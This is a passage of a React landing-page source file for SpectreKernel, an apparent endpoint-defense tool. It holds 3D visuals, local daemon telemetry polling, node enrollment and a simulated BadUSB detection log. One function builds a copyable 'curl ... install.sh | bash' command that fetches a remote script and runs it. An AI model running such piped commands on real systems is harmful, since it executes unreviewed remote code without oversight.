import React, { useState, useEffect, useRef } from 'react';
import * as THREE from 'three';
import {
  Cpu,
  Zap,
  Lock,
  Flame,
  ShieldCheck,
  Download,
  Terminal,
  CheckCircle2,
  Sparkles,
  ArrowRight,
  Key,
  Copy,
  Layers,
  ShieldAlert,
  ChevronRight,
  Play,
  Activity,
  Crosshair,
  Radio,
  Sun,
  Moon,
  Volume2,
  VolumeX,
  HelpCircle,
  ChevronDown,
  Sliders,
  Info,
  PieChart,
  BarChart3,
  Target,
  Server,
  RefreshCw,
  AlertTriangle,
  Database,
  Check
} from 'lucide-react';

/* 🔊 Synthesized Mechanical Key Switch Audio Engine (Web Audio API) */
const playMechanicalSwitchSound = (isMuted, type = 'down') => {
  if (isMuted) return;
  try {
    const AudioCtx = window.AudioContext || window.webkitAudioContext;
    if (!AudioCtx) return;
    const ctx = new AudioCtx();

    if (type === 'down') {
      // Tactile Key Switch Downstroke Click
      const osc = ctx.createOscillator();
      const gain = ctx.createGain();

      osc.type = 'triangle';
      osc.frequency.setValueAtTime(1400, ctx.currentTime);
      osc.frequency.exponentialRampToValueAtTime(220, ctx.currentTime + 0.035);

      gain.gain.setValueAtTime(0.25, ctx.currentTime);
      gain.gain.exponentialRampToValueAtTime(0.001, ctx.currentTime + 0.035);

      osc.connect(gain);
      gain.connect(ctx.destination);
      osc.start();
      osc.stop(ctx.currentTime + 0.035);
    } else {
      // Key Upstroke Bottom-Out Mechanical Thock
      const osc = ctx.createOscillator();
      const gain = ctx.createGain();

      osc.type = 'sine';
      osc.frequency.setValueAtTime(420, ctx.currentTime);
      osc.frequency.exponentialRampToValueAtTime(90, ctx.currentTime + 0.045);

      gain.gain.setValueAtTime(0.18, ctx.currentTime);
      gain.gain.exponentialRampToValueAtTime(0.001, ctx.currentTime + 0.045);

      osc.connect(gain);
      gain.connect(ctx.destination);
      osc.start();
      osc.stop(ctx.currentTime + 0.045);
    }
  } catch (e) {
    // Ignore audio context errors if browser requires initial click
  }
};


/* -------------------------------------------------------------------------- */
/* 🌊 DYNAMIC 3D DUAL-MESH CANVAS WITH LIGHT/DARK THEME ADAPTATION           */
/* -------------------------------------------------------------------------- */
function DynamicCyberCanvas({ darkMode }) {
  const mountRef = useRef(null);

  useEffect(() => {
    const mount = mountRef.current;
    if (!mount) return;

    // 1. Scene & Camera Setup with Dynamic Fog & Start Warp Fly-In Position
    const scene = new THREE.Scene();
    scene.fog = new THREE.FogExp2(darkMode ? 0x090d16 : 0xf8fafc, 0.012);

    const camera = new THREE.PerspectiveCamera(55, window.innerWidth / window.innerHeight, 0.1, 1000);
    // Start Camera high up in outer sky for dramatic 3D fly-in & drop-settle on load
    camera.position.set(0, 150, 220);
    camera.lookAt(0, 0, 0);

    const renderer = new THREE.WebGLRenderer({ alpha: true, antialias: true });
    renderer.setSize(window.innerWidth, window.innerHeight);
    renderer.setPixelRatio(Math.min(window.devicePixelRatio, 2));
    mount.appendChild(renderer.domElement);

    // 2. Extra Large Primary Cyan Mesh (300x200) - Starts high in sky for drop-settle
    const geo1 = new THREE.PlaneGeometry(300, 200, 48, 32);
    const mat1 = new THREE.MeshBasicMaterial({
      color: darkMode ? 0x38bdf8 : 0x0284c7,
      wireframe: true,
      transparent: true,
      opacity: darkMode ? 0.4 : 0.3
    });
    const mesh1 = new THREE.Mesh(geo1, mat1);
    mesh1.rotation.x = -Math.PI / 2.2;
    mesh1.position.y = 140; // Starts sky high on load
    scene.add(mesh1);

    // 3. Extra Large Secondary Indigo Mesh (300x200) - Starts high in sky for drop-settle
    const geo2 = new THREE.PlaneGeometry(300, 200, 36, 24);
    const mat2 = new THREE.MeshBasicMaterial({
      color: darkMode ? 0x818cf8 : 0x4f46e5,
      wireframe: true,
      transparent: true,
      opacity: darkMode ? 0.25 : 0.18
    });
    const mesh2 = new THREE.Mesh(geo2, mat2);
    mesh2.rotation.x = -Math.PI / 2.2;
    mesh2.position.y = 110; // Starts sky high on load
    scene.add(mesh2);

    // 4. Flowing 3D Data Cubes (45 Glowing Wireframe Cubes)
    const cubeCount = 45;
    const cubeGroup = new THREE.Group();
    const cubes = [];

    const boxGeo = new THREE.BoxGeometry(1.6, 1.6, 1.6);
    const boxWireGeo = new THREE.BoxGeometry(2.0, 2.0, 2.0);

    for (let i = 0; i < cubeCount; i++) {
      const isCyan = i % 2 === 0;
      const boxMat = new THREE.MeshBasicMaterial({
        color: isCyan ? (darkMode ? 0x0284c7 : 0x38bdf8) : (darkMode ? 0x6366f1 : 0x818cf8),
        transparent: true,
        opacity: darkMode ? 0.7 : 0.5
      });

      const wireMat = new THREE.MeshBasicMaterial({
        color: isCyan ? 0x0284c7 : 0x4338ca,
        wireframe: true,
        transparent: true,
        opacity: 0.85
      });

      const cubeMesh = new THREE.Mesh(boxGeo, boxMat);
      const wireMesh = new THREE.Mesh(boxWireGeo, wireMat);
      cubeMesh.add(wireMesh);

      const x = (Math.random() - 0.5) * 180;
      const y = -10 + (Math.random() - 0.5) * 14;
      const z = (Math.random() - 0.5) * 55;
      const startOffsetY = 90 + Math.random() * 120; // Cascading sky height offset

      cubeMesh.position.set(x, y + startOffsetY, z);
      cubeMesh.rotation.set(Math.random() * Math.PI, Math.random() * Math.PI, 0);

      cubeGroup.add(cubeMesh);
      cubes.push({
        mesh: cubeMesh,
        speedX: 0.2 + Math.random() * 0.3,
        rotX: (Math.random() - 0.5) * 0.03,
        rotY: (Math.random() - 0.5) * 0.03,
        initialY: y,
        offsetY: startOffsetY
      });
    }
    scene.add(cubeGroup);

    // 5. Glowing Ambient Particle Dust (350 Particles)
    const particleCount = 350;
    const particleGeo = new THREE.BufferGeometry();
    const particlePositions = new Float32Array(particleCount * 3);
    const particleVelocities = [];

    for (let i = 0; i < particleCount; i++) {
      const x = (Math.random() - 0.5) * 220;
      const y = (Math.random() - 0.5) * 90;
      const z = (Math.random() - 0.5) * 80;

      particlePositions[i * 3] = x;
      particlePositions[i * 3 + 1] = y;
      particlePositions[i * 3 + 2] = z;

      particleVelocities.push({
        x: (Math.random() - 0.5) * 0.05,
        y: (Math.random() - 0.5) * 0.05,
        z: (Math.random() - 0.5) * 0.05
      });
    }

    particleGeo.setAttribute('position', new THREE.BufferAttribute(particlePositions, 3));
    const particleMat = new THREE.PointsMaterial({
      color: darkMode ? 0x38bdf8 : 0x0284c7,
      size: 1.8,
      transparent: true,
      opacity: darkMode ? 0.8 : 0.6,
      blending: THREE.AdditiveBlending
    });

    const particleSystem = new THREE.Points(particleGeo, particleMat);
    scene.add(particleSystem);

    // 6. Highly Responsive Mouse Parallax Tracker
    let mouseX = 0;
    let mouseY = 0;
    let targetX = 0;
    let targetY = 0;

    const handleMouseMove = (e) => {
      mouseX = (e.clientX / window.innerWidth) * 2 - 1;
      mouseY = -(e.clientY / window.innerHeight) * 2 + 1;
    };
    window.addEventListener('mousemove', handleMouseMove);

    const handleResize = () => {
      camera.aspect = window.innerWidth / window.innerHeight;
      camera.updateProjectionMatrix();
      renderer.setSize(window.innerWidth, window.innerHeight);
    };
    window.addEventListener('resize', handleResize);

    // 7. Animation Loop (Smooth 3D Swoop Fly-In & Drop-Settle Transition)
    let clock = new THREE.Clock();
    let animId;

    const animate = () => {
      const time = clock.getElapsedTime();

      targetX += (mouseX - targetX) * 0.06;
      targetY += (mouseY - targetY) * 0.06;

      // 🎥 3D Camera Sky Swoop Fly-In (From Z=220 Y=150 down to Z=50 Y=18 rest level)
      camera.position.z += (50 - camera.position.z) * 0.03;
      camera.position.y += ((18 + targetY * -4) - camera.position.y) * 0.03;
      camera.position.x += ((targetX * 7) - camera.position.x) * 0.03;
      camera.lookAt(targetX * 4, 0, 0);

      // 🌊 Primary & Secondary 3D Wireframe Meshes Sky Drop-Settle
      mesh1.position.y += (-10 - mesh1.position.y) * 0.035;
      mesh2.position.y += (-20 - mesh2.position.y) * 0.035;

      // Animate Mesh 1 Sine Waves
      const p1 = geo1.attributes.position;
      for (let i = 0; i < p1.count; i++) {
        const u = p1.getX(i);
        const v = p1.getY(i);
        const z = Math.sin(u * 0.08 + time * 1.4) * 3.2 + Math.cos(v * 0.1 + time * 1.1) * 2.2;
        p1.setZ(i, z);
      }
      p1.needsUpdate = true;

      // Animate Mesh 2 Waves
      const p2 = geo2.attributes.position;
      for (let i = 0; i < p2.count; i++) {
        const u = p2.getX(i);
        const v = p2.getY(i);
        const z = Math.cos(u * 0.06 + time * 1.2) * 3.5 + Math.sin(v * 0.12 + time * 0.9) * 2.0;
        p2.setZ(i, z);
      }
      p2.needsUpdate = true;

      // Dynamic Mesh Tilt Based on Mouse Movement
      mesh1.rotation.z = targetX * 0.08;
      mesh2.rotation.z = targetX * 0.08;
      mesh1.rotation.y = targetX * 0.05;
      mesh2.rotation.y = targetX * 0.05;

      // 🧊 Flowing 3D Data Cubes Cascading Drop-Settle
      cubes.forEach((item) => {
        item.offsetY += (0 - item.offsetY) * 0.028; // Smooth exponential drop-settle
        item.mesh.position.x += item.speedX;
        item.mesh.position.y = item.initialY + item.offsetY + Math.sin(item.mesh.position.x * 0.06 + time * 2.2) * 2.0;
        item.mesh.rotation.x += item.rotX;
        item.mesh.rotation.y += item.rotY;

        if (item.mesh.position.x > 90) {
          item.mesh.position.x = -90;
        }
      });

      // Update Particle System
      const pPos = particleGeo.attributes.position;
      for (let i = 0; i < particleCount; i++) {
        let px = pPos.getX(i) + particleVelocities[i].x;
        let py = pPos.getY(i) + particleVelocities[i].y;
        let pz = pPos.getZ(i) + particleVelocities[i].z;

        if (px > 110 || px < -110) particleVelocities[i].x *= -1;
        if (py > 45 || py < -45) particleVelocities[i].y *= -1;
        if (pz > 40 || pz < -40) particleVelocities[i].z *= -1;

        pPos.setX(i, px);
        pPos.setY(i, py);
        pPos.setZ(i, pz);
      }
      pPos.needsUpdate = true;

      // Dynamic Camera Parallax Sway
      camera.position.x = targetX * 22;
      camera.position.y = 18 + targetY * 14;
      camera.lookAt(0, 0, 0);

      renderer.render(scene, camera);
      animId = requestAnimationFrame(animate);
    };

    animate();

    return () => {
      window.removeEventListener('mousemove', handleMouseMove);
      window.removeEventListener('resize', handleResize);
      cancelAnimationFrame(animId);
      if (mount && renderer.domElement) {
        mount.removeChild(renderer.domElement);
      }
      renderer.dispose();
    };
  }, [darkMode]);

  return <div ref={mountRef} className="fixed inset-0 pointer-events-none z-0 opacity-85" />;
}

/* -------------------------------------------------------------------------- */
/* 🌫️ SUBTLE FROSTED GLASS HUD (FOG ON GLASS EFFECT + HIGH READABILITY)       */
/* -------------------------------------------------------------------------- */
export default function App() {
  const [darkMode, setDarkMode] = useState(false); // DEFAULT = LIGHT MODE!
  const [soundEnabled, setSoundEnabled] = useState(true); // Tactile Web Audio SFX!
  const [mouseTilt, setMouseTilt] = useState({ x: 0, y: 0 }); // 3D Mouse Parallax Tilt!
  const [activeViewport, setActiveViewport] = useState('telemetry'); // DEFAULT = LIVE eBPF FEED!
  const [copiedCmd, setCopiedCmd] = useState(false);
  const [copiedKey, setCopiedKey] = useState(false);
  const [generatedKey, setGeneratedKey] = useState(null);
  const [copiedAttackCmd, setCopiedAttackCmd] = useState(null);

  // 🌐 Live Daemon Telemetry State
  const [engineConnected, setEngineConnected] = useState(false);
  const [authRequired, setAuthRequired] = useState(false);
  const [nodeToken, setNodeToken] = useState(() => sessionStorage.getItem('spectre_node_token') || '');
  const [enrollStatus, setEnrollStatus] = useState('');
  const [isRefreshing, setIsRefreshing] = useState(false);
  const [telemetrySubTab, setTelemetrySubTab] = useState('all'); // 'all', 'threats', 'fim', 'soar', 'rules'
  const [telemetryData, setTelemetryData] = useState({
    hardware_uuid: 'SEARCHING...',
    hostname: 'LOCALHOST',
    ebpf_active: false,
    last_latency_us: null,
    telemetry: [],
    total_events: 0,
    total_threats: 0,
    fim_violations: [],
    soar_reports: [],
    active_rules: []
  });

  const fetchTelemetry = async (manual = false) => {
    if (manual) setIsRefreshing(true);
    try {
      const headers = { 'Accept': 'application/json' };
      if (nodeToken.trim()) {
        headers['X-Spectre-Token'] = nodeToken.trim();
      }
      const res = await fetch('http://127.0.0.1:5001/api/v1/telemetry', { headers });
      if (res.status === 401) {
        setAuthRequired(true);
        setEngineConnected(false);
        return;
      }
      if (res.ok) {
        const data = await res.json();
        if (data) {
          setAuthRequired(false);
          setTelemetryData({
            hardware_uuid: data.hardware_uuid || 'SPECTRE-HW-ACTIVE',
            hostname: data.hostname || 'LOCALHOST',
            ebpf_active: Boolean(data.ebpf_active),
            last_latency_us: data.last_latency_us ?? null,
            telemetry: Array.isArray(data.telemetry) ? data.telemetry : [],
            total_events: data.total_events ?? (data.telemetry ? data.telemetry.length : 0),
            total_threats: data.total_threats ?? 0,
            fim_violations: Array.isArray(data.fim_violations) ? data.fim_violations : [],
            soar_reports: Array.isArray(data.soar_reports) ? data.soar_reports : [],
            active_rules: Array.isArray(data.active_rules) ? data.active_rules : []
          });
          setEngineConnected(true);
        }
      } else {
        setEngineConnected(false);
      }
    } catch (err) {
      setAuthRequired(false);
      setEngineConnected(false);
    } finally {
      if (manual) setTimeout(() => setIsRefreshing(false), 300);
    }
  };

  useEffect(() => {
    fetchTelemetry();
    const interval = setInterval(() => fetchTelemetry(false), 2500);
    return () => clearInterval(interval);
  }, [nodeToken]);

  // Genuine Installer Customization & FAQ State
  const [installMode, setInstallMode] = useState('enforce');
  const [entropyLevel, setEntropyLevel] = useState('7.0');
  const [openFaq, setOpenFaq] = useState(null);

  // CrowdStrike-Style Architecture Wheel Node State
  const [activeArcNode, setActiveArcNode] = useState(0);

  const handleMouseMoveHero = (e) => {
    const rect = e.currentTarget.getBoundingClientRect();
    const x = (e.clientX - rect.left) / rect.width - 0.5;
    const y = (e.clientY - rect.top) / rect.height - 0.5;
    setMouseTilt({ x: x * 14, y: y * -14 });
  };

  const handleMouseLeaveHero = () => {
    setMouseTilt({ x: 0, y: 0 });
  };

  // Interactive Simulator State
  const [simState, setSimState] = useState({
    running: false,
    threatDetected: false,
    logs: [
      '[KERNEL ENGINE] SpectreKernel eBPF Ring 0 Probes active on sys_enter_execve boundary',
      '[SECURITY MONITOR] Real-time syscall entropy telemetry online.'
    ]
  });

  const getDynamicInstallCommand = () => {
    return `curl -fsSL https://raw.githubusercontent.com/RavishGupta194/SpectreKernel/main/install.sh | bash -s -- --mode=${installMode} --entropy=${entropyLevel}`;
  };

  const handleCopyCommand = () => {
    navigator.clipboard.writeText(getDynamicInstallCommand());
    setCopiedCmd(true);
    setTimeout(() => setCopiedCmd(false), 3000);
  };

  const handleGenerateKey = async () => {
    if (!nodeToken.trim()) {
      setEnrollStatus('Daemon X-Spectre-Token required to enroll a node via /api/v1/node/enroll.');
      return;
    }
    setEnrollStatus('Requesting enrollment key from local daemon...');
    try {
      const res = await fetch('http://127.0.0.1:5001/api/v1/node/enroll', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          'X-Spectre-Token': nodeToken.trim()
        },
        body: JSON.stringify({ tier: 'Local Endpoint Sensor', lease_days: 30 })
      });
      const data = await res.json();
      if (res.ok && data.node_enrollment_key) {
        setGeneratedKey(data.node_enrollment_key);
        setEnrollStatus(data.message || 'Node enrolled on backend.');
      } else {
        setEnrollStatus(data.message || `Enrollment rejected (HTTP ${res.status}).`);
      }
    } catch (err) {
      setEnrollStatus('Cannot reach local daemon at 127.0.0.1:5001.');
    }
  };

  const handleCopyKey = () => {
    if (!generatedKey) return;
    navigator.clipboard.writeText(generatedKey);
    setCopiedKey(true);
    setTimeout(() => setCopiedKey(false), 3000);
  };

  const handleDirectGitHubDownload = async (filename) => {
    const rawUrl = `https://raw.githubusercontent.com/RavishGupta194/SpectreKernel/main/${filename}`;
    try {
      const res = await fetch(rawUrl);
      if (!res.ok) throw new Error('Fetch failed');
      const text = await res.text();
      const blob = new Blob([text], { type: 'text/plain' });
      const blobUrl = URL.createObjectURL(blob);
      const a = document.createElement('a');
      a.href = blobUrl;
      a.download = filename;
      document.body.appendChild(a);
      a.click();
      document.body.removeChild(a);
      URL.revokeObjectURL(blobUrl);
    } catch (err) {
      window.open(rawUrl, '_blank');
    }
  };

  const runAttackSimulation = () => {
    setSimState({
      running: true,
      threatDetected: false,
      logs: [
        '[UI DEMO PREVIEW] Illustrative attack flow preview (run tests/ for live kernel verification)',
        '[SIMULATED VECTOR] Emulating Flipper Zero / BadUSB HID payload sequence...'
      ]
    });

    setTimeout(() => {
      setSimState((prev) => ({
        ...prev,
        logs: [
          ...prev.logs,
          '⚠️ [DEMO TRACE] Illustrative sys_enter_execve() + entropy evaluation stage',
          '[DEMO METRIC] Sample Chunk Entropy H(X) = 7.94 >= 7.0 threshold'
        ]
      }));
    }, 1000);

    setTimeout(() => {
      setSimState((prev) => ({
        running: false,
        threatDetected: true,
        logs: [
          ...prev.logs,
          '🔴 [DEMO ACTION] Simulated containment dispatched (see tests/run_verification_suite.py for live benchmarks).',
          '🛡️ [FORENSICS] Sample incident snapshot schema ready in SOC HUD.'
        ]
      }));
    }, 2200);
  };

  return (
    <div className={`min-h-screen font-sans transition-colors duration-300 relative overflow-hidden ${darkMode
        ? 'bg-[#070b14] text-slate-100 selection:bg-cyan-500/30 selection:text-cyan-200'
        : 'bg-[#f8fafc] text-slate-900 selection:bg-cyan-500/20 selection:text-cyan-900'
      }`}>

      {/* 3D WebGL Background Canvas */}
      <DynamicCyberCanvas darkMode={darkMode} />

      {/* Radial Background Aura */}
      <div className={`absolute top-[-150px] left-1/2 -translate-x-1/2 w-[1300px] h-[650px] blur-[160px] rounded-full pointer-events-none -z-10 ${darkMode
          ? 'bg-gradient-to-tr from-cyan-600/20 via-indigo-600/15 to-purple-600/10'
          : 'bg-gradient-to-tr from-sky-200/50 via-indigo-200/40 to-purple-200/30'
        }`} />

      {/* Top Navbar Header with Eye-Zoom 3D Entrance (Level 1) */}
      <header className={`border-b sticky top-0 z-50 px-6 py-4 transition-colors animate-eye-zoom-1 ${darkMode
          ? 'border-slate-800/80 bg-[#070b14]/70 backdrop-blur-xl'
          : 'border-slate-200/80 bg-white/75 backdrop-blur-xl shadow-sm'
        }`}>
        <div className="max-w-6xl mx-auto flex items-center justify-between">
          <div className="flex items-center gap-3">
            <div className={`w-10 h-10 rounded-2xl flex items-center justify-center font-bold relative ${darkMode ? 'bg-cyan-500/10 border border-cyan-500/30 text-cyan-400' : 'bg-slate-900 text-white shadow-md'
              }`}>
              <Cpu className="w-5 h-5" />
              <div className="absolute -top-1 -right-1 w-2.5 h-2.5 rounded-full bg-emerald-400 ring-2 ring-white animate-pulse" />
            </div>
            <div>
              <span className={`text-xl font-black tracking-tight block ${darkMode ? 'text-white' : 'text-slate-950'}`}>
                SpectreKernel
              </span>
              <span className={`text-[11px] font-semibold block -mt-0.5 ${darkMode ? 'text-slate-400' : 'text-slate-500'}`}>
                Ring 0 eBPF Telemetry
              </span>
            </div>
          </div>

          <div className={`hidden md:flex items-center gap-8 text-xs font-bold tracking-wide uppercase ${darkMode ? 'text-slate-300' : 'text-slate-700'
            }`}>
            <a href="#enrollment" className="hover:text-cyan-600 transition-colors flex items-center gap-1.5">
              <Key className="w-3.5 h-3.5 text-cyan-500" /> Fleet Enrollment
            </a>
            <a href="#features" className="hover:text-indigo-600 transition-colors flex items-center gap-1.5">
              <Radio className="w-3.5 h-3.5 text-indigo-500" /> Features
            </a>
            <a href="#pipeline" className="hover:text-purple-600 transition-colors flex items-center gap-1.5">
              <Crosshair className="w-3.5 h-3.5 text-purple-500" /> Command Console
            </a>
            <a href="#hardware" className="hover:text-emerald-600 transition-colors flex items-center gap-1.5">
              <ShieldCheck className="w-3.5 h-3.5 text-emerald-500" /> BadUSB Defense
            </a>
          </div>

          {/* Live eBPF Engine Status Badge in Header */}
          <a
            href="#pipeline"
            onClick={() => {
              setActiveViewport('telemetry');
              playMechanicalSwitchSound(!soundEnabled, 'down');
            }}
            className={`hidden lg:flex items-center gap-2 px-3.5 py-1.5 rounded-xl border text-[11px] font-mono font-bold transition-all shadow-xs ${engineConnected
                ? darkMode
                  ? 'bg-emerald-500/10 border-emerald-500/30 text-emerald-400 hover:bg-emerald-500/20'
                  : 'bg-emerald-50 border-emerald-300 text-emerald-700 hover:bg-emerald-100'
                : darkMode
                  ? 'bg-rose-500/10 border-rose-500/30 text-rose-400 hover:bg-rose-500/20'
                  : 'bg-rose-50 border-rose-200 text-rose-700 hover:bg-rose-100'
              }`}
            title={engineConnected ? "SpectreKernel Engine Online on Port 5001" : "SpectreKernel Engine Offline on Port 5001"}
          >
            <span className={`w-2 h-2 rounded-full ${engineConnected ? 'bg-emerald-500 animate-pulse' : 'bg-rose-500'}`} />
            <span>{engineConnected ? `eBPF ENGINE: ONLINE (${telemetryData.hostname})` : 'eBPF ENGINE: OFFLINE'}</span>
          </a>

          <div className="flex items-center gap-3">
            {/* Sound FX Toggle Button */}
            <button
              onClick={() => {
                const next = !soundEnabled;
                setSoundEnabled(next);
                playMechanicalSwitchSound(!next, 'down');
              }}
              className={`p-2.5 rounded-xl border transition-all ${darkMode
                  ? 'bg-slate-800/80 border-slate-700 text-cyan-400 hover:bg-slate-700'
                  : 'bg-white/80 border-slate-300 text-slate-700 hover:bg-slate-50'
                }`}
              title={soundEnabled ? "Tactile Sound FX: ON" : "Tactile Sound FX: MUTED"}
            >
              {soundEnabled ? <Volume2 className="w-4 h-4 text-cyan-500" /> : <VolumeX className="w-4 h-4 text-slate-400" />}
            </button>

            {/* Theme Toggle Button */}
            <button
              onClick={() => setDarkMode(!darkMode)}
              className={`p-2.5 rounded-xl border transition-all ${darkMode
                  ? 'bg-slate-800/80 border-slate-700 text-amber-300 hover:bg-slate-700'
                  : 'bg-white/80 border-slate-300 text-slate-700 hover:bg-slate-50'
                }`}
              title="Toggle Light/Dark Mode"
            >
              {darkMode ? <Sun className="w-4 h-4" /> : <Moon className="w-4 h-4" />}
            </button>

            <button
              onClick={() => handleDirectGitHubDownload('install.bat')}
              className={`font-bold px-5 py-2.5 rounded-xl text-xs transition-all shadow-md flex items-center gap-2 ${darkMode
                  ? 'bg-cyan-500/20 border border-cyan-500/40 text-cyan-300 hover:bg-cyan-500/30'
                  : 'bg-slate-900 hover:bg-slate-800 text-white'
                }`}
            >
              <Download className="w-4 h-4 text-cyan-400" /> Download Installer
            </button>
          </div>
        </div>
      </header>

      {/* 1. HERO HEADER SECTION with Eye-Zoom 3D Entrance */}
      <section className="pt-20 pb-16 px-6 max-w-5xl mx-auto text-center space-y-8 relative z-10 [perspective:1200px]">
        <div className={`animate-eye-zoom-2 inline-flex items-center gap-3 px-4 py-2 rounded-2xl border text-xs font-bold font-mono shadow-sm ${darkMode
            ? 'bg-slate-900/60 backdrop-blur-md border-slate-800 text-white'
            : 'bg-white/60 backdrop-blur-md border-slate-200 text-slate-900'
          }`}>
          <div className={`w-2 h-2 rounded-full ${engineConnected ? 'bg-emerald-500 animate-ping' : authRequired ? 'bg-amber-500' : 'bg-slate-400'}`} />
          <span className="text-cyan-600 font-extrabold">
            {engineConnected
              ? '[ DAEMON CONNECTED ]'
              : authRequired
                ? '[ AUTH TOKEN REQUIRED ]'
                : '[ DAEMON OFFLINE ]'}
          </span>
          <span className="text-slate-400">|</span>
          <span className={darkMode ? 'text-slate-300' : 'text-slate-600'}>
            {engineConnected
              ? (telemetryData.ebpf_active ? 'Linux eBPF Tracepoints: Active' : 'Userspace Guard Mode')
              : 'Sensor Status: Standby'}
          </span>
        </div>

        <h1 className={`animate-eye-zoom-2 text-4xl sm:text-6xl font-black tracking-tight max-w-4xl mx-auto leading-[1.12] ${darkMode ? 'text-white' : 'text-slate-950'
          }`}>
          Hybrid Endpoint Defense. <br className="hidden sm:inline" />
          <span className="text-transparent bg-clip-text bg-gradient-to-r from-cyan-600 via-indigo-600 to-purple-600">
            Evidence-Based Detection.
          </span>
        </h1>

        <p className={`animate-eye-zoom-3 text-base sm:text-lg max-w-2xl mx-auto leading-relaxed font-semibold ${darkMode ? 'text-slate-300' : 'text-slate-700'
          }`}>
          SpectreKernel combines Windows user-mode HID/command guards (Raw Input &amp; <code className={`font-mono font-bold px-2 py-0.5 rounded border ${darkMode ? 'bg-cyan-950 text-cyan-300 border-cyan-800' : 'bg-cyan-100 text-slate-950 border-cyan-300'
            }`}>WH_KEYBOARD_LL</code>) with asynchronous Linux eBPF tracepoints.
        </p>

        {/* True Connected 3D Mechanical Keycaps (Locked 3D Geometry + Tactile Switch Audio) */}
        <div className="animate-eye-zoom-3 flex flex-col sm:flex-row items-center justify-center gap-14 max-w-2xl mx-auto pt-10 pb-10 [perspective:1000px]">

          {/* Windows 3D Keycap (.bat) */}
          <div className="w-full sm:w-1/2 relative group select-none">
            <button
              onClick={() => {
                playMechanicalSwitchSound(!soundEnabled, 'down');
                handleDirectGitHubDownload('install.bat');
              }}
              onMouseEnter={() => playMechanicalSwitchSound(!soundEnabled, 'down')}
              onMouseDown={() => playMechanicalSwitchSound(!soundEnabled, 'down')}
              onMouseUp={() => playMechanicalSwitchSound(!soundEnabled, 'up')}
              className="w-full relative transition-all duration-150 ease-out select-none [transform:rotateX(18deg)_rotateY(-22deg)] hover:[transform:rotateX(18deg)_rotateY(-22deg)_translate(-8px,8px)] active:[transform:rotateX(18deg)_rotateY(-22deg)_translate(-16px,16px)]"
            >
              {/* 1. TOP DISH SURFACE (Main Front Face - Whitish Porcelain Ambient Sky Gradient) */}
              <div className="relative z-20 w-full bg-gradient-to-tr from-white via-[#f8fafc] to-[#e0f2fe]/40 border-2 border-slate-500 rounded-xl px-7 py-5 flex items-center justify-center gap-4 min-h-[76px] shadow-[inset_0_2px_4px_rgba(255,255,255,1)]">
                <div className="w-10 h-10 rounded-xl bg-cyan-500/10 border border-cyan-400/30 flex items-center justify-center text-cyan-600 font-bold shrink-0 group-hover:bg-cyan-600 group-hover:text-white transition-all group-hover:scale-110">
                  {/* Official Windows Brand Logo */}
                  <svg className="w-5 h-5 fill-current" viewBox="0 0 88 88">
                    <path d="M0 12.402l35.687-4.86.016 34.423-35.67.203zm35.67 33.529l.028 34.453L0 75.58V45.728zm4.326-38.995L88 0v41.212l-48.004.308zm48.004 38.647L88 88l-48.004-6.688-.016-34.908z" />
                  </svg>
                </div>
                <div className="text-left">
                  <div className="flex items-center gap-1.5">
                    <span className="w-2 h-2 rounded-full bg-cyan-500 animate-pulse" />
                    <span className="text-xs font-mono font-black text-cyan-900 tracking-wider">WINDOWS (.BAT)</span>
                  </div>
                  <span className="text-slate-950 font-black text-sm tracking-tight block -mt-0.5">Direct Install</span>
                </div>
              </div>

              {/* 2. CONNECTED LEFT 3D WALL (Whitish Gradient Shading) */}
              <div className="absolute top-[8px] bottom-[-16px] -left-[16px] w-[16px] bg-gradient-to-b from-[#f8fafc] via-[#f1f5f9] to-[#e2e8f0] border-y-2 border-l-2 border-slate-500 rounded-l-xl [transform:skewY(-45deg)] z-10" />

              {/* 3. CONNECTED BOTTOM 3D WALL (Whitish Gradient Shading) */}
              <div className="absolute -bottom-[16px] left-[-8px] right-[8px] h-[16px] bg-gradient-to-r from-[#f1f5f9] via-[#e2e8f0] to-[#cbd5e1] border-x-2 border-b-2 border-slate-500 rounded-b-xl [transform:skewX(-45deg)] z-10" />
            </button>
          </div>

          {/* Linux 3D Keycap (.sh) */}
          <div className="w-full sm:w-1/2 relative group select-none">
            <button
              onClick={() => {
                playMechanicalSwitchSound(!soundEnabled, 'down');
                handleDirectGitHubDownload('install.sh');
              }}
              onMouseEnter={() => playMechanicalSwitchSound(!soundEnabled, 'down')}
              onMouseDown={() => playMechanicalSwitchSound(!soundEnabled, 'down')}
              onMouseUp={() => playMechanicalSwitchSound(!soundEnabled, 'up')}
              className="w-full relative transition-all duration-150 ease-out select-none [transform:rotateX(18deg)_rotateY(-22deg)] hover:[transform:rotateX(18deg)_rotateY(-22deg)_translate(-8px,8px)] active:[transform:rotateX(18deg)_rotateY(-22deg)_translate(-16px,16px)]"
            >
              {/* 1. TOP DISH SURFACE (Main Front Face - Whitish Porcelain Ambient Indigo Gradient) */}
              <div className="relative z-20 w-full bg-gradient-to-tr from-white via-[#f8fafc] to-[#e0e7ff]/40 border-2 border-slate-500 rounded-xl px-7 py-5 flex items-center justify-center gap-4 min-h-[76px] shadow-[inset_0_2px_4px_rgba(255,255,255,1)]">
                <div className="w-10 h-10 rounded-xl bg-indigo-500/10 border border-indigo-400/30 flex items-center justify-center text-indigo-600 font-bold shrink-0 group-hover:bg-indigo-600 group-hover:text-white transition-all group-hover:scale-110">
                  {/* Official Linux Tux Brand Logo */}
                  <svg className="w-5 h-5 fill-current" viewBox="0 0 24 24">
                    <path d="M12.003 2c-2.298 0-4.162 1.761-4.162 4.022 0 .976.368 1.868.966 2.549C7.472 9.07 6.5 10.373 6.5 12.003c0 1.295.617 2.457 1.583 3.237-.732 1.054-1.25 2.378-1.25 3.76 0 .552.448 1 1 1h8.337c.552 0 1-.448 1-1 0-1.382-.518-2.706-1.25-3.76.966-.78 1.583-1.942 1.583-3.237 0-1.63-.972-2.933-2.307-3.432.598-.681.966-1.573.966-2.549C16.165 3.761 14.301 2 12.003 2zm-1.5 4.5a.75.75 0 1 1 1.5 0 .75.75 0 0 1-1.5 0zm3 0a.75.75 0 1 1 1.5 0 .75.75 0 0 1-1.5 0z" />
                  </svg>
                </div>
                <div className="text-left">
                  <div className="flex items-center gap-1.5">
                    <span className="w-2 h-2 rounded-full bg-indigo-500 animate-pulse" />
                    <span className="text-xs font-mono font-black text-indigo-900 tracking-wider">LINUX (.SH)</span>
                  </div>
                  <span className="text-slate-950 font-black text-sm tracking-tight block -mt-0.5">Direct Install</span>
                </div>
              </div>

              {/* 2. CONNECTED LEFT 3D WALL (Whitish Gradient Shading) */}
